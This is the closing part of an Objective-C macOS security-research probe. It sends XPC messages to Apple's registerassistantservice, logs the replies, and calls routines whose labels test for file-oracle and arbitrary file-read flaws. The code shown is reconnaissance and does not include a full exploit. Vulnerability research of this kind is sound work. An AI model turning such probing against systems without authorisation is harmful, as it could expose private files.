        xpc_dictionary_set_string(msg, "preference-key", keys[i]);

        __block BOOL done = NO;
        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                logMsg("    %s -> ", keys[i]);
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    logMsg("ERROR\n");
                } else if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                        if (xpc_get_type(value) == XPC_TYPE_STRING) {
                            logMsg("[%s]=\"%s\" ", key, xpc_dictionary_get_string(reply, key));
                        } else if (xpc_get_type(value) == XPC_TYPE_INT64) {
                            logMsg("[%s]=%lld ", key, xpc_dictionary_get_int64(reply, key));
                        } else if (xpc_get_type(value) == XPC_TYPE_BOOL) {
                            logMsg("[%s]=%s ", key, xpc_dictionary_get_bool(reply, key) ? "true" : "false");
                        } else {
                            logMsg("[%s]=<%s> ", key, xpc_type_get_name(xpc_get_type(value)));
                        }
                        return true;
                    });
                    logMsg("\n");
                } else {
                    logMsg("%s\n", xpc_type_get_name(xpc_get_type(reply)));
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:1.5];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * MAIN
 * ================================================================ */

int main(int argc, char *argv[]) {
    @autoreleasepool {
        g_log = fopen("/Users/dmaynor/code/apple-vuln-research/artifacts/cmio-probe/register_xpc_probe.log", "w");

        logMsg("==============================================\n");
        logMsg("registerassistantservice File Oracle/Read Probe\n");
        logMsg("PID: %d  UID: %d  EUID: %d\n", getpid(), getuid(), geteuid());
        logMsg("Date: %s\n", [[[NSDate date] description] UTF8String]);
        logMsg("==============================================\n");

        probeAllEndpoints();        /* Task 1 */
        testGetPreferenceImage();   /* Task 2: file read via preference-image */
        testPreferenceValueOps();   /* Task 2b: all message types */
        analyzeFileReadMethods();   /* Task 2c: preference domain & value analysis */
        testPreferenceTriggeredReads();  /* Task 3 */
        testContinuityAudioFileOps();    /* Task 4 */
        testExtensionPathProcessing();   /* Task 5 */

        logMsg("\n==============================================\n");
        logMsg("Probe complete.\n");
        logMsg("==============================================\n");

        if (g_log) fclose(g_log);
    }
    return 0;
}
